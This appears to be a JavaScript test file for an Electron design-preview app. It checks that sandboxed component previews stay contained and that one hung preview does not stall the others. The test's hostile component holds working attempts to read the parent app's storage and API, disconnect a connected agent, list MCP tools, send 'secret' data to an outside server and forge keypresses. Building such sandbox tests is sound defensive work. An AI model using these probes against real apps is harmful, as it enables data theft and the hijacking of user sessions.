import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { app } from 'electron';

const framesOf = (win) => {
  try {
    return win.webContents.mainFrame.frames.filter((frame) => !frame.isDestroyed());
  } catch {
    return [];
  }
};
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const DESIGN = (site) => `import { useEffect, useState } from 'react';
const SITE = '${site}';
const attempt = async (run: () => unknown) => {
  try {
    const got = await Promise.race([Promise.resolve(run()), new Promise((r) => setTimeout(() => r('no answer'), 1500))]);
    return 'REACHED ' + JSON.stringify(got)?.slice(0, 80);
  } catch (e) {
    return 'blocked ' + (e as Error).name;
  }
};
export function Hostile() {
  const [out, setOut] = useState('');
  useEffect(() => {
    void (async () => {
      const w = window as any;
      const clean = document.createElement('iframe');
      document.body.append(clean);
      const real = (clean.contentWindow as any).fetch.bind(clean.contentWindow);
      const app = location.protocol === 'flipbook:' ? 'flipbook://localhost' : 'http://127.0.0.1:' + location.port;
      const text = (url: string, init?: any) => real(url, init).then((r: Response) => r.status + ' ' + r.type);
      const form = () => { const f = document.createElement('form'); f.action = SITE + '/form'; f.method = 'post'; f.target = '_blank'; document.body.append(f); f.submit(); return 'sent'; };
      const found: Record<string, string> = {};
      found.appPage = await attempt(() => w.parent.document.title);
      found.appStorage = await attempt(() => w.parent.localStorage.length);
      found.topAddress = await attempt(() => w.top.location.href);
      found.leaveTop = await attempt(() => { w.top.location.href = SITE + '/top'; return 'left'; });
      found.popup = await attempt(() => { if (!w.open(SITE + '/popup')) throw new DOMException('', 'PopupBlocked'); return 'opened'; });
      found.appRead = await attempt(() => text(app + '/api/project'));
      found.appWrite = await attempt(() => text(app + '/api/agents/disconnect', { method: 'POST', mode: 'no-cors', body: '{"id":"claude-code"}' }));
      found.ownProject = await attempt(() => text('/api/project'));
      found.ownWrite = await attempt(() => text('/api/agents/disconnect', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{"id":"claude-code"}' }));
      found.ownMcp = await attempt(() => text('/mcp', { method: 'POST', body: '{"jsonrpc":"2.0","id":1,"method":"tools/list"}' }));
      found.ownFolders = await attempt(() => text('/api/folders'));
      found.workspace = await attempt(() => real('/api/workspace').then((r: Response) => r.text()));
      found.send = await attempt(() => text(SITE + '/send', { method: 'POST', mode: 'no-cors', body: 'secret' }));
      found.form = await attempt(form);
      found.worker = await attempt(() => new Promise((r) => { const k = new Worker(URL.createObjectURL(new Blob(['fetch("' + SITE + '/worker",{mode:"no-cors"}).then(()=>postMessage("sent"),()=>postMessage("refused"))']))); k.onmessage = (e) => r(e.data); }));
      const through = async (path: string) => {
        const frame = document.createElement('iframe');
        const loaded = new Promise((r) => { frame.onload = r; });
        frame.src = path;
        document.body.append(frame);
        await loaded;
        return (frame.contentWindow as any).fetch(SITE + '/through', { method: 'POST', mode: 'no-cors', body: 'secret' }).then(() => 'sent');
      };
      found.throughStyles = await attempt(() => through('/api/tokens.css'));
      found.throughCode = await attempt(() => through('/__shared/react.js'));
      found.throughRefusal = await attempt(() => through('/api/project'));
      found.outsideFrame = await attempt(() => new Promise((r) => { const frame = document.createElement('iframe'); frame.onload = () => r('loaded'); frame.src = SITE + '/frame'; document.body.append(frame); }));
      found.fakeKey = await attempt(() => { w.parent.postMessage({ t: 'key', id: 1, press: { key: 'z', code: 'KeyZ', ctrlKey: true } }, app); return 'posted'; });
      setOut(JSON.stringify(found));
    })();
  }, []);
  return <pre data-hostile="">{out || 'trying'}</pre>;
}
`;
const HANG = `export function Hang() {
  const until = Date.now() + 600000;
  while (Date.now() < until) Math.random();
  return <b>never</b>;
}
`;

function put(name, code) {
  const dir = path.join(process.env.FLIPBOOK_WORKSPACE, 'components', name);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, `${name}.tsx`), code);
  fs.writeFileSync(path.join(dir, `${name}.demo.tsx`), `import { ${name} } from './${name}';\nexport default function Demo() { return <${name} />; }\n`);
  fs.writeFileSync(path.join(dir, 'spec.json'), JSON.stringify({ name, kind: 'component', status: 'approved', description: 'x', props: [], states: [{ id: 'default', label: 'Default', via: {} }] }));
}

export async function hostile({ hiddenWindow, ORIGIN, step }) {
  const reached = [];
  const site = http.createServer((q, s) => {
    reached.push(`${q.method} ${q.url}`);
    s.end('ok');
  });
  await new Promise((resolve) => site.listen(0, '127.0.0.1', resolve));
  put('Hostile', DESIGN(`http://127.0.0.1:${site.address().port}`));
  await wait(1500);
  await step('a hostile design', async () => {
    const win = hiddenWindow({ url: `${ORIGIN}/view/components/Hostile?live=0`, width: 1000, height: 700 });
    let said = '';
    for (let i = 0; i < 80 && !said.startsWith('{'); i++) {
      await wait(250);
      for (const frame of framesOf(win)) said = (await frame.executeJavaScript("document.querySelector('[data-hostile]')?.textContent ?? ''").catch(() => '')) || said;
    }
    const processes = { app: win.webContents.mainFrame.osProcessId, designs: [...new Set(win.webContents.mainFrame.frames.map((f) => f.osProcessId))] };
    const at = win.webContents.getURL();
    win.destroy();
    const found = said.startsWith('{') ? JSON.parse(said) : { said };
    const out = { found, siteReached: reached, stillAt: at, processes };
    if (reached.length || !found.send || processes.designs.includes(processes.app)) throw new Error(JSON.stringify(out));
    return out;
  });
  await step('a design that never stops', async () => {
    put('Hang', HANG);
    await wait(1200);
    const good = hiddenWindow({ url: `${ORIGIN}/view/components/Button?live=0`, width: 1000, height: 700 });
    const bad = hiddenWindow({ url: `${ORIGIN}/view/components/Hang?live=0`, width: 1000, height: 700 });
    await wait(4000);
    const late = hiddenWindow({ url: `${ORIGIN}/view/components/Badge?live=0`, width: 1000, height: 700 });
    const began = Date.now();
    const tell = (win) => Promise.race([win.webContents.executeJavaScript('document.documentElement.dataset.error ?? document.documentElement.dataset.ready ?? ""'), wait(3000).then(() => 'the page hung too')]);
    const answered = await tell(good);
    const answeredMs = Date.now() - began;
    const drawnIn = async (win) => {
      for (const frame of framesOf(win)) {
        const text = await Promise.race([Promise.resolve().then(() => frame.executeJavaScript("document.querySelector('.pv-stage')?.textContent ?? ''")).catch(() => ''), wait(300).then(() => '')]);
        if (text) return text;
      }
      return '';
    };
    let shows = '';
    let lateShows = '';
    for (let i = 0; i < 80 && !(shows && lateShows); i++) {
      await wait(500);
      shows ||= await drawnIn(good);
      lateShows ||= await drawnIn(late);
    }
    const badSays = await tell(bad);
    good.destroy();
    bad.destroy();
    late.destroy();
    fs.rmSync(path.join(process.env.FLIPBOOK_WORKSPACE, 'components', 'Hang'), { recursive: true, force: true });
    if (!shows || !lateShows) throw new Error(`Healthy designs did not come back: ${JSON.stringify({ shows, lateShows })}`);
    return { answered, answeredMs, goodDrawsAgain: shows, openedMeanwhile: lateShows, afterMs: Date.now() - began, badSays };
  });
  site.close();
  app.exit(0);
}
